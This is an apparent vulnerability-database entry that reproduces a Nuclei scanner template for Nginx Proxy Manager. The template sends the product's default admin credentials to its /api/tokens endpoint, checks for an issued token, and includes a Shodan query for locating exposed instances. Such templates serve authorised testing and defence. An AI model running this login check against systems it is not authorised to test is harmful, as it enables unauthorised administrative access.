---
title: 'nginx-proxy-manager-default-login: Nginx Proxy Manager - Default Login'
cve: ''
severity: 高危
type: ''
vendor: nginx
product: Nginx Proxy Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nginx/nginx-proxy-manager-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Xq95yVbHv8pWWNoOi_J5U4Y4nV-cAqv4t9Pe60cezj65_dA1lRrTNasWb2tHqt3byZrmzI52SZLo8rZPgWfV377QZ4qfZwYhr8k6743W1A
references:
- https://nginxproxymanager.com/setup/
- https://www.truenas.com/community/threads/what-is-the-default-login-for-nginx-proxy-manager-as-deployed-from-truenas-scale.110388/
- https://stackoverflow.com/questions/74080316/first-login-to-nginx-proxy-manager-not-working-pushing-sign-in-button-does-noth
- https://www.theserverside.com/blog/Coffee-Talk-Java-News-Stories-and-Opinions/How-to-setup-the-Nginx-Proxy-Manager-example
- https://1gbits.com/blog/nginx-proxy-manager-default-login/
- https://github.com/NginxProxyManager/nginx-proxy-manager/issues/2754
- https://nginxproxymanager.com/
- https://www.rapidseedbox.com/blog/nginx-proxy-manager
- https://github.com/NginxProxyManager/nginx-proxy-manager/discussions/1634
- https://s4e.io/tools/nginx-proxy-manager-default-login-scanner
---

# nginx-proxy-manager-default-login: Nginx Proxy Manager - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Xq95yVbHv8pWWNoOi_J5U4Y4nV-cAqv4t9Pe60cezj65_dA1lRrTNasWb2tHqt3byZrmzI52SZLo8rZPgWfV377QZ4qfZwYhr8k6743W1A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Nginx Proxy Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Default Nginx Proxy Manager credentials was discovered.

## PoC

```yaml
id: nginx-proxy-manager-default-login

info:
  name: Nginx Proxy Manager - Default Login
  author: barttran2000
  severity: high
  description: |
    Default Nginx Proxy Manager credentials was discovered.
  metadata:
    shodan-query: html:"Nginx Proxy Manager"
    verified: true
    max-request: 1
  tags: nginx,proxy-manager,default-login,vuln

http:
  - raw:
      - |
        POST /api/tokens HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"identity": "admin@example.com","secret": "changeme"}

    matchers:
      - type: dsl
        dsl:
          - contains_all(body, "{\"token", "expires\":")
          - contains(content_type, "application/json")
          - status_code == 200
        condition: and
# digest: 490a0046304402205c89edd8fdfdf1f71d3da36ace3a9d279705595fd81768ecfb96a268f9622d7e022022805ab4811a80fe959ce1d1d67525537b4b83135349c06e5024125d47746fab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nginx-proxy-manager-default-login-nginx-proxy-manager-default-login.yaml`](../../pocs/2025/2025_nginx-proxy-manager-default-login-nginx-proxy-manager-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nginx/nginx-proxy-manager-default-login.yaml
- https://nginxproxymanager.com/setup/
- https://www.truenas.com/community/threads/what-is-the-default-login-for-nginx-proxy-manager-as-deployed-from-truenas-scale.110388/
- https://stackoverflow.com/questions/74080316/first-login-to-nginx-proxy-manager-not-working-pushing-sign-in-button-does-noth
- https://www.theserverside.com/blog/Coffee-Talk-Java-News-Stories-and-Opinions/How-to-setup-the-Nginx-Proxy-Manager-example
- https://1gbits.com/blog/nginx-proxy-manager-default-login/
- https://github.com/NginxProxyManager/nginx-proxy-manager/issues/2754
- https://nginxproxymanager.com/
- https://www.rapidseedbox.com/blog/nginx-proxy-manager
- https://github.com/NginxProxyManager/nginx-proxy-manager/discussions/1634
- https://s4e.io/tools/nginx-proxy-manager-default-login-scanner
